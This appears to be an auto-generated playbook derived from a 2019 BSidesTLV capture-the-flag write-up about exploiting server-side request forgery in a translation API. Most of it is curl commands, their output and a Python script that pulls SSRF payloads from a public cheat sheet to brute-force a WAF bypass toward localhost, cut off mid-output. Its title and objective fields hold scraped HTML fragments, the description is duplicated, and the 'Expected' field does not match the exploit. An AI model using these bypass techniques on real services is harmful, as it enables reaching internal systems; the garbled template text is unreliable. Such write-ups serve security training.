# Example Domain\n\n \n \n <meta name=\"viewport\" content=\"width=devi

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-54CFC1325F440741`
> Repository: Dvd848/CTFs
> Original path: 2019_BSidesTLV/Translation_As_A_Service.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_BSidesTLV/Translation_As_A_Service.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** 2019 BSidesTLV
**Difficulty:** 

## Description

Moving from one language to another can be rather difficult. Translation As A Service is a system that will allow you to smoothly use our own custom and unique translation algorithm, to transition from your own language to another. http://translate.challenges.bsidestlv.com/

## Concept

Moving from one language to another can be rather difficult. Translation As A Service is a system that will allow you to smoothly use our own custom and unique translation algorithm, to transition from your own language to another. http://translate.challenges.bsidestlv.com/

## Objective

Reproduce the documented solution for Example Domain\n\n \n \n <meta name=\"viewport\" content=\"width=devi and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution

## Tools

curl, python

## Phases

### exploitation: Solution

We access the site and see a user interface which allows translating fron English to Spanish: For example: After playing around a bit, it appeared that the service is vulnerable to SSRF:

```bash
root@kali:/media/sf_CTFs/bsidestlv/Translation_As_A_Service# curl http://translate.challenges.bsidestlv.com/api/translate?text=http://example.com
{"status":200,"content":"

html

\n

\n

\n

Example Domain\n\n \n \n \n \n body {\n background-color: #f0f0f2;\n margin: 0;\n padding: 0;\n font-family: \"Open Sans\", \"Helvetica Neue\", Helvetica, Arial, sans-serif;\n \n }\n div {\n width: 600px;\n margin: 5em auto;\n padding: 50px;\n background-color: #fff;\n border-radius: 1em;\n }\n a:link, a:visited {\n color: #38488f;\n text-decoration: none;\n }\n @media (max-width: 700px) {\n body {\n background-color: #fff;\n }\n div {\n width: auto;\n margin: 0 auto;\n border-radius: 0;\n padding: 1em;\n }\n }\n  \n\n\n\n\n Example Domain\n This domain is established to be used for illustrative examples in documents. You may use this\n domain in examples without prior coordination or asking for permission.\n More information...\n\n\n\n"} ``` We can see that if we request a URI, we get the source code. What if we try to access localhost? ```console root@kali:/media/sf_CTFs/bsidestlv/Translation_As_A_Service# curl http://translate.challenges.bsidestlv.com/api/translate?text=http://localhost {"status":400,"content":"\n \n \n Our SuperWAF has detected suspicous behaviour...\n \n \n "} ``` The request is being blocked by a WAF. If it's based on a blacklist, we might be able to bypass it using a different way to express localhost. [PayloadAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery) is very helpful with this. We can use the following Python script to try anything that looks like a URI from the cheat sheet: ```python import requests ssrf_list = requests.get("https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/Server%20Side%20Request%20Forgery/README.md") blacklist = ["SuperWAF", "no content", "Internal Server Error"] for line in ssrf_list.text.split("\n"): if line.startswith("http"): print ("Attempting: '{}'".format(line)) r = requests.get("http://translate.challenges.bsidestlv.com/api/translate?text={}".format(line.rstrip())) if not any([blacklist_item in r.text for blacklist_item in blacklist]): print (r.text) break ``` The output: ```console root@kali:/media/sf_CTFs/bsidestlv/Translation_As_A_Service# python ssrf.py Attempting: 'http://127.0.0.1:80' Attempting: 'http://127.0.0.1:443' Attempting: 'http://127.0.0.1:22' Attempting: 'http://0.0.0.0:80' Attempting: 'http://0.0.0.0:443' Attempting: 'http://0.0.0.0:22' Attempting: 'http://localhost:80' Attempting: 'http://localhost:443' Attempting: 'http
```

**Expected:** root@kali:/media/sf_CTFs/bsidestlv/Translation_As_A_Service# curl http://translate.challenges.bsidestlv.com/api/translate?text=test
{"status":200,"content":"prueba"}

## Source

- Repository: `Dvd848/CTFs`
- Path: `2019_BSidesTLV/Translation_As_A_Service.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_BSidesTLV/Translation_As_A_Service.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
